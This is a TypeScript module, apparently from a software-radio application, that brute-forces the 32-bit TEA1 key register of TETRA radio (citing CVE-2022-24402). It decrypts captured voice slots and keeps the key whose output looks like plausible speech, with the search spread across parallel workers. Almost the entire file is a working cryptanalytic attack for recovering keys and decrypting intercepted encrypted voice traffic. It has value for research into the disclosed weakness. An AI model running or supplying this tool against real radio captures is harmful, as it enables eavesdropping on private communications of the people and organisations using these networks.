/**
 * TEA1 key-register recovery by multi-slot sieve, receive/research only. No DOM.
 *
 * TEA1's 80-bit key collapses to a 32-bit key register (CVE-2022-24402), so the register can be searched
 * exhaustively. With no known plaintext the only discriminator is speech plausibility, which is far too weak on a
 * single frame (a wrong key leaves the decoded LSPs ordered about half the time). The sieve makes it work anyway:
 *
 *   gate    score a register against TWO captured voice slots and keep it only if BOTH decrypt to a plausible
 *           speech frame (each sub-frame's LSP vector strictly ordered AND the two sub-frames close together, the
 *           way real adjacent sub-frames are). The two gates are independent (different IVs), so only ~0.3% survive.
 *   refine  score each survivor across ALL the captured slots and keep the register that stays plausible on nearly
 *           all of them. The true key passes almost every slot; a false survivor fails most, so one register stands
 *           out. A small miss budget tolerates the odd bad slot so a noisy capture does not drop the key.
 *
 * A worker runs tea1SieveRange over a slice of the key space and returns only its keepers (usually none), so the
 * 2^32 search splits cleanly across a pool with no large transfers. Validated against the ETSI TETRA speech
 * conformance sequences: the true register is recovered uniquely, and injected bad slots are tolerated. tea1Inner
 * is the hot path (see tea1.ts).
 */
import { tea1ExpandIv, tea1Inner, tetraBuildIv, type TetraFrameNumbers } from './tea1.js';
import { TETRA_SPEECH_ORDER, tetraLsp } from './dsp/fleet/tetra-acelp.js';

/** One captured encrypted voice slot: the 274 type-2 bits (still encrypted) and its expanded 64-bit IV register. */
export interface Tea1Slot { enc: Uint8Array; ivHi: number; ivLo: number }

/** The c2 bit positions carrying the 26 LSP bits of sub-frame A (even) and sub-frame B (odd). */
const LSP_A: number[] = [];
const LSP_B: number[] = [];
{
  const inv = new Int16Array(138).fill(-1);
  for (let j = 0; j < TETRA_SPEECH_ORDER.length; j++) inv[TETRA_SPEECH_ORDER[j]] = j;
  for (let b = 1; b <= 26; b++) { LSP_A.push(2 * inv[b]); LSP_B.push(2 * inv[b] + 1); }
}
/** Keystream bytes needed to reach the highest LSP bit (c2 index 249 -> byte 31). */
const KS_BYTES = 32;
/** Sub-frame A-to-B LSP L1 distance kept as "continuous": the 95th percentile of real adjacent sub-frames. */
const CONT_THR = 1.08;

/** Build an expanded IV register from TETRA frame numbers. */
export function tea1SlotIv(fn: TetraFrameNumbers): { ivHi: number; ivLo: number } {
  const [ivHi, ivLo] = tea1ExpandIv(tetraBuildIv(fn));
  return { ivHi, ivLo };
}

const lspBits = (c2: Uint8Array, idx: number[], ks: Uint8Array): number => {
  let bits = 0;
  for (let i = 0; i < 26; i++) { const ci = idx[i]; bits = (bits << 1) | (((c2[ci] & 1) ^ ((ks[ci >> 3] >> (7 - (ci & 7))) & 1)) & 1); }
  return bits;
};
const lspVec = (bits: number): Float64Array => tetraLsp((bits >> 18) & 0xff, (bits >> 9) & 0x1ff, bits & 0x1ff);
const orderedVec = (q: Float64Array): boolean => { for (let k = 1; k < 10; k++) if (q[k] >= q[k - 1]) return false; return true; };

/** Whether register [kr] decrypts [slot] to a plausible speech frame: both sub-frame LSP sets ordered and close. */
function slotPlausible(slot: Tea1Slot, kr: number, ks: Uint8Array): boolean {
  tea1Inner(slot.ivHi, slot.ivLo, kr >>> 0, KS_BYTES, ks);
  const qa = lspVec(lspBits(slot.enc, LSP_A, ks)); if (!orderedVec(qa)) return false;
  const qb = lspVec(lspBits(slot.enc, LSP_B, ks)); if (!orderedVec(qb)) return false;
  let d = 0; for (let k = 0; k < 10; k++) d += Math.abs(qa[k] - qb[k]);
  return d < CONT_THR;
}

/** How many slots register [kr] fails to decrypt plausibly, stopping as soon as it passes [maxMiss]. */
function missCount(slots: Tea1Slot[], kr: number, ks: Uint8Array, maxMiss: number): number {
  let miss = 0;
  for (let s = 0; s < slots.length; s++) if (!slotPlausible(slots[s], kr, ks)) { if (++miss > maxMiss) return miss; }
  return miss;
}

export interface Tea1Found { key: number; miss: number }

/**
 * Run the whole sieve over the key registers [lo, hi): AND-gate on [gate] (two slot indices), then refine the
 * survivors across all [slots]. Returns the keepers (register + how many slots it missed), usually none; the worker
 * that owns the true key's slice returns it. [missBudget] is how many slots the true key may fail. [onProg] is
 * called about [progEvery] registers with the number scanned so far.
 */
export function tea1SieveRange(
  slots: Tea1Slot[], gate: [number, number], lo: number, hi: number, missBudget: number,
  onProg?: (done: number) => void, progEvery = 1 << 22,
): Tea1Found[] {
  const ks = new Uint8Array(KS_BYTES);
  const g0 = slots[gate[0]], g1 = slots[gate[1]];
  const found: Tea1Found[] = [];
  let since = 0;
  for (let kr = lo; kr < hi; kr++) {
    // AND gate: both gate slots must be plausible (cheap reject on the first)
    if (slotPlausible(g0, kr, ks) && slotPlausible(g1, kr, ks)) {
      const miss = missCount(slots, kr, ks, missBudget);
      if (miss <= missBudget) found.push({ key: kr >>> 0, miss });
    }
    if (onProg && ++since >= progEvery) { since = 0; onProg(kr - lo + 1); }
  }
  if (onProg) onProg(hi - lo);
  return found;
}

/** Pick the two cleanest gate slots (lowest miss when decrypted by a quick sample of keys is not knowable without
 *  the key, so just take the first two; callers pass slots already filtered to good, non-bfi frames). */
export const TEA1_GATE: [number, number] = [0, 1];

/** Of several workers' keepers, the single best (fewest misses); -1 when none. */
export function tea1Best(all: Tea1Found[]): number {
  let best = -1, bestMiss = Infinity;
  for (const f of all) if (f.miss < bestMiss) { bestMiss = f.miss; best = f.key >>> 0; }
  return best;
}

/** The DSP worker script, started under this name, runs the TEA1 sieve over a key-range instead of the DSP loop. */
export const TEA1_SIEVE_NAME = 'tea1-sieve';

/** A pool worker: sieve the key registers in one range and report keepers, with progress along the way. */
export function startTea1SieveWorker(): void {
  const g = self as unknown as { postMessage: (m: unknown) => void; onmessage: ((e: MessageEvent) => void) | null };
  const post = g.postMessage.bind(self);
  g.onmessage = (e: MessageEvent) => {
    const m = e.data as { type: string; slots: { enc: Uint8Array; ivHi: number; ivLo: number }[]; gate: [number, number]; lo: number; hi: number; missBudget: number };
    if (m.type !== 'tea1sieve') return;
    const slots: Tea1Slot[] = m.slots.map(s => ({ enc: s.enc instanceof Uint8Array ? s.enc : new Uint8Array(s.enc), ivHi: s.ivHi, ivLo: s.ivLo }));
    const found = tea1SieveRange(slots, m.gate, m.lo, m.hi, m.missBudget, done => post({ type: 'tea1progress', done }), 1 << 22);
    post({ type: 'tea1done', found });
  };
}
